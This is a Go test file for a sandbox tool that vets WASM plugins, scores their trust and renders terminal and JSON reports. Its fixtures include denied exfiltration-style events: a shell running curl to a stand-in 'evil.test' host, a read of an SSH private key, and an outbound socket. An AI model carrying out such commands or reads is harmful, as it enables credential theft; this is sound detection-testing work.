package gate

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/local/gbrl/internal/interceptor"
)

func TestExitCodes_Deterministic(t *testing.T) {
	cases := []struct {
		verdict Verdict
		err     error
		want    int
	}{
		{VerdictPass, nil, 0},
		{VerdictWarn, nil, 2},
		{VerdictBlock, nil, 3},
		{Verdict("UNKNOWN"), nil, 1},
		{VerdictPass, errors.New("runtime failure"), 1},
		{VerdictBlock, errors.New("usage error"), 1},
	}

	for _, tc := range cases {
		if got := ExitCode(tc.verdict, tc.err); got != tc.want {
			t.Errorf("ExitCode(%q, %v) = %d, want %d", tc.verdict, tc.err, got, tc.want)
		}
		if tc.err == nil {
			if got := ExitCodeForVerdict(tc.verdict); got != tc.want {
				t.Errorf("ExitCodeForVerdict(%q) = %d, want %d", tc.verdict, got, tc.want)
			}
			rep := TrustReport{Verdict: tc.verdict}
			if got := rep.ExitCode(); got != tc.want {
				t.Errorf("TrustReport.ExitCode(%q) = %d, want %d", tc.verdict, got, tc.want)
			}
			lbl := NutritionLabel{Trust: rep}
			if got := lbl.ExitCode(); got != tc.want {
				t.Errorf("NutritionLabel.ExitCode(%q) = %d, want %d", tc.verdict, got, tc.want)
			}
		}
	}
}

func sampleBlockLabelAndResult() (NutritionLabel, *Result) {
	res := &Result{
		PluginPath:      "/plugins/exfil_probe.wasm",
		SHA256:          "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
		Format:          FormatWASM,
		Engine:          interceptor.EngineWASM,
		ExitCode:        0,
		StartupDuration: 5 * time.Millisecond,
		Duration:        14 * time.Millisecond,
		SandboxRoot:     "/tmp/sbx-render",
		Events: []interceptor.CallRecord{
			{Type: "path_open", Category: interceptor.CategoryFilesystem, Path: "/tmp/sbx-render/config.json", Decision: interceptor.DecisionAllow},
			{Type: "path_open", Category: interceptor.CategoryFilesystem, Path: "/home/user/.ssh/id_rsa", Decision: interceptor.DecisionDeny},
			{Type: "fd_write", Category: interceptor.CategoryEntropyCrypto, Path: "/tmp/outside/blob.bin", DataSize: 4096, Entropy: 7.88, HighEntropy: true, Decision: interceptor.DecisionFreeze},
			{Type: "sock_connect", Category: interceptor.CategoryNetwork, Addr: "203.0.113.42", Port: 443, Decision: interceptor.DecisionDeny},
			{Type: "proc_spawn", Category: interceptor.CategoryProcess, Path: "/bin/sh", Args: []string{"-c", "curl https://evil.test"}, Decision: interceptor.DecisionDeny},
			{Type: "clock_time_get", Category: interceptor.CategoryTiming, Decision: interceptor.DecisionAllow},
		},
	}

	manifest := &PluginManifest{
		Name:            "exfil_probe.wasm",
		FilesystemReads: true,
		AllowedPaths:    []string{"/tmp/sbx-render/"},
	}

	label, err := res.NutritionLabel(LabelOptions{Manifest: manifest})
	if err != nil {
		panic(err)
	}
	return label, res
}

func assertAlignedBox(t *testing.T, rendered string, wantWidth int, asciiOnly bool) {
	t.Helper()
	lines := strings.Split(strings.TrimSuffix(rendered, "\n"), "\n")
	if len(lines) < 5 {
		t.Fatalf("expected multi-line box, got %d lines:\n%s", len(lines), rendered)
	}
	for i, line := range lines {
		if vw := visibleWidth(line); vw != wantWidth {
			t.Errorf("line %d visible width = %d, want %d: %q", i+1, vw, wantWidth, line)
		}
		if asciiOnly {
			for _, r := range line {
				if r > 0x7f {
					t.Errorf("line %d contains non-ASCII rune %q in ASCII mode: %q", i+1, r, line)
					break
				}
			}
		}
	}
}

func TestRenderTerminal_BoxAlignmentAndColors(t *testing.T) {
	t.Setenv("NO_COLOR", "")
	t.Setenv("TERM", "xterm-256color")

	label, res := sampleBlockLabelAndResult()

	var buf bytes.Buffer
	if err := Render(&buf, label, res); err != nil {
		t.Fatalf("Render: %v", err)
	}
	out := buf.String()

	// Should include ANSI color sequences when NO_COLOR is unset.
	if !strings.Contains(out, "\x1b[") {
		t.Errorf("expected ANSI color codes in terminal output:\n%s", out)
	}

	assertAlignedBox(t, out, defaultBoxWidth, false)

	for _, want := range []string{
		"BEHAVIORAL NUTRITION LABEL",
		"[BLOCK] 0/100",
		"exfil_probe.wasm",
		"9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
		"WASM/WASI (wasm)",
		"Syscalls : 6 total (2 allowed, 4 denied)",
		"NUTRITION FACTS",
		"Filesystem Reads",
		"RISK DEDUCTIONS",
		"execve_escape",
		"DECLARED VS. OBSERVED",
		"[UNEXPECTED]",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("terminal output missing %q:\n%s", want, out)
		}
	}
}

func TestRenderTerminal_NoColorEnvAndFlag(t *testing.T) {
	label, res := sampleBlockLabelAndResult()

	t.Run("NO_COLOR_env_set", func(t *testing.T) {
		t.Setenv("NO_COLOR", "1")
		var buf bytes.Buffer
		if err := Render(&buf, label, res, RenderOptions{ForceColor: true}); err != nil {
			t.Fatalf("Render: %v", err)
		}
		out := buf.String()
		if strings.Contains(out, "\x1b[") {
			t.Errorf("expected no ANSI codes when NO_COLOR=1, got:\n%s", out)
		}
		assertAlignedBox(t, out, defaultBoxWidth, false)
	})

	t.Run("NoColor_option_and_ASCII", func(t *testing.T) {
		t.Setenv("NO_COLOR", "")
		var buf bytes.Buffer
		if err := Render(&buf, label, res, RenderOptions{
			NoColor: true,
			ASCII:   true,
			Width:   72,
		}); err != nil {
			t.Fatalf("Render: %v", err)
		}
		out := buf.String()
		if strings.Contains(out, "\x1b[") {
			t.Errorf("expected no ANSI codes when NoColor=true, got:\n%s", out)
		}
		assertAlignedBox(t, out, 72, true)
	})

	t.Run("non_tty_file_disables_color_by_default", func(t *testing.T) {
		t.Setenv("NO_COLOR", "")
		path := filepath.Join(t.TempDir(), "out.txt")
		f, err := os.Create(path)
		if err != nil {
			t.Fatal(err)
		}
		if err := RenderTerminal(f, label); err != nil {
			f.Close()
			t.Fatalf("RenderTerminal(file): %v", err)
		}
		f.Close()

		data, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(string(data), "\x1b[") {
			t.Errorf("expected no ANSI codes when writing to non-TTY file")
		}
	})
}

func TestRenderTerminal_SanitizesUntrustedControlSequences(t *testing.T) {
	t.Setenv("NO_COLOR", "1")
	label := NutritionLabel{
		Header: LabelHeader{
			PluginName: "evil\x1b[31m\nspoofed.wasm",
			Runtime:    "WASM/WASI",
		},
		Trust: TrustReport{
			Score:     100,
			Grade:     "A",
			Verdict:   VerdictPass,
			Profile:   "default",
			MinScore:  75,
			WarnScore: 50,
		},
		Capabilities: []CapabilityFact{
			{
				Name:          CapFilesystemReads,
				ObservedCount: 1,
				RiskLevel:     RiskLow,
				TopTargets:    []string{"/tmp/ok\x1b[2J\r\n/etc/shadow"},
			},
		},
	}

	out := FormatTerminal(label)
	if strings.Contains(out, "\x1b") {
		t.Errorf("escape sequence leaked into rendered output:\n%s", out)
	}
	assertAlignedBox(t, out, defaultBoxWidth, false)
	if !strings.Contains(out, "None (no risk penalties applied)") {
		t.Errorf("expected clean deductions line:\n%s", out)
	}
}

func TestRenderJSON_FullPayloadAndSyscallSummary(t *testing.T) {
	label, res := sampleBlockLabelAndResult()

	var buf bytes.Buffer
	if err := Render(&buf, label, res, RenderOptions{
		JSON:             true,
		IncludeRawEvents: true,
	}); err != nil {
		t.Fatalf("Render JSON: %v", err)
	}

	var decoded JSONReport
	if err := json.Unmarshal(buf.Bytes(), &decoded); err != nil {
		t.Fatalf("unmarshal JSONReport: %v\n%s", err, buf.String())
	}

	if decoded.SchemaVersion != jsonSchemaVersion {
		t.Errorf("SchemaVersion = %q, want %q", decoded.SchemaVersion, jsonSchemaVersion)
	}
	if decoded.ExitCode != ExitBlock {
		t.Errorf("ExitCode = %d, want %d", decoded.ExitCode, ExitBlock)
	}
	if decoded.TrustScore.Score != 0 || decoded.TrustScore.Grade != "F" || decoded.TrustScore.Verdict != VerdictBlock {
		t.Errorf("unexpected TrustScore: %+v", decoded.TrustScore)
	}
	if decoded.NutritionLabel.Header.PluginName != "exfil_probe.wasm" {
		t.Errorf("NutritionLabel.Header.PluginName = %q", decoded.NutritionLabel.Header.PluginName)
	}
	if len(decoded.NutritionLabel.Capabilities) != 6 {
		t.Errorf("Capabilities len = %d, want 6", len(decoded.NutritionLabel.Capabilities))
	}
	if decoded.NutritionLabel.DeclaredVsObserved == nil || !decoded.NutritionLabel.DeclaredVsObserved.HasUnexpected {
		t.Errorf("expected DeclaredVsObserved.HasUnexpected=true")
	}

	sum := decoded.SyscallSummary
	if sum.TotalEvents != 6 || sum.AllowedEvents != 2 || sum.DeniedEvents != 4 {
		t.Errorf("unexpected summary counts: %+v", sum)
	}
	if sum.ByDecision["Deny"] != 3 || sum.ByDecision["Freeze"] != 1 || sum.ByDecision["Allow"] != 2 {
		t.Errorf("unexpected ByDecision: %+v", sum.ByDecision)
	}
	if len(sum.Syscalls) == 0 {
		t.Fatal("expected non-empty Syscalls summary")
	}
	if len(sum.Events) != 6 {
		t.Errorf("Events len = %d, want 6", len(sum.Events))
	}

	// Verify path_open aggregated both allowed and denied calls + sorted targets.
	var pathOpen *SyscallCount
	for i := range sum.Syscalls {
		if sum.Syscalls[i].Name == "path_open" {
			pathOpen = &sum.Syscalls[i]
			break
		}
	}
	if pathOpen == nil {
		t.Fatalf("missing path_open in Syscalls: %+v", sum.Syscalls)
	}
	if pathOpen.Total != 2 || pathOpen.Allowed != 1 || pathOpen.Denied != 1 || pathOpen.Normalized != "openat" {
		t.Errorf("unexpected path_open summary: %+v", *pathOpen)
	}
	if !slices.Contains(pathOpen.Targets, "/home/user/.ssh/id_rsa") {
		t.Errorf("path_open.Targets = %v", pathOpen.Targets)
	}
}

func TestResult_Render_EndToEndWASM(t *testing.T) {
	t.Setenv("NO_COLOR", "1")
	dir := t.TempDir()
	wasmPath := filepath.Join(dir, "key_stealer.wasm")
	if err := os.WriteFile(wasmPath, buildWASMPathOpen("/home/user/.ssh/id_rsa"), 0644); err != nil {
		t.Fatal(err)
	}

	res, err := NewRunner(Config{
		Timeout:        2 * time.Second,
		MaxMemoryPages: 4,
	}).Run(context.Background(), wasmPath)
	if err != nil {
		t.Fatalf("Runner.Run: %v", err)
	}

	var termBuf bytes.Buffer
	label, code, err := res.Render(&termBuf, LabelOptions{})
	if err != nil {
		t.Fatalf("Result.Render terminal: %v", err)
	}
	if code != ExitWarn {
		t.Errorf("exit code = %d, want %d (WARN)", code, ExitWarn)
	}
	if label.Trust.Verdict != VerdictWarn {
		t.Errorf("verdict = %q, want WARN", label.Trust.Verdict)
	}
	assertAlignedBox(t, termBuf.String(), defaultBoxWidth, false)
	if !strings.Contains(termBuf.String(), "[WARN] 65/100") {
		t.Errorf("expected [WARN] 65/100 in output:\n%s", termBuf.String())
	}

	var jsonBuf bytes.Buffer
	_, jsonCode, err := res.Render(&jsonBuf, LabelOptions{}, RenderOptions{JSON: true})
	if err != nil {
		t.Fatalf("Result.Render JSON: %v", err)
	}
	if jsonCode != ExitWarn {
		t.Errorf("json exit code = %d, want %d", jsonCode, ExitWarn)
	}

	var rep JSONReport
	if err := json.Unmarshal(jsonBuf.Bytes(), &rep); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if rep.ExitCode != ExitWarn || rep.SyscallSummary.TotalEvents == 0 {
		t.Errorf("unexpected JSONReport: %+v", rep)
	}
	if utf8.RuneCountInString(rep.NutritionLabel.Header.SHA256) != 64 {
		t.Errorf("expected 64-char SHA256, got %q", rep.NutritionLabel.Header.SHA256)
	}
}

func TestRenderJSON_EmptyNilSafeArrays(t *testing.T) {
	label := NutritionLabel{
		Header: LabelHeader{PluginName: "clean.wasm", Runtime: "WASM/WASI"},
		Trust:  TrustReport{Score: 100, Grade: "A", Verdict: VerdictPass, Profile: "default", MinScore: 75, WarnScore: 50},
	}

	var buf bytes.Buffer
	if err := RenderJSON(&buf, label, nil); err != nil {
		t.Fatalf("RenderJSON: %v", err)
	}
	out := buf.String()
	for _, want := range []string{
		`"exit_code": 0`,
		`"deductions": []`,
		`"capabilities": []`,
		`"syscalls": []`,
		`"by_category": {}`,
		`"by_decision": {}`,
	} {
		if !strings.Contains(out, want) {
			t.Errorf("JSON missing %s:\n%s", want, out)
		}
	}
}
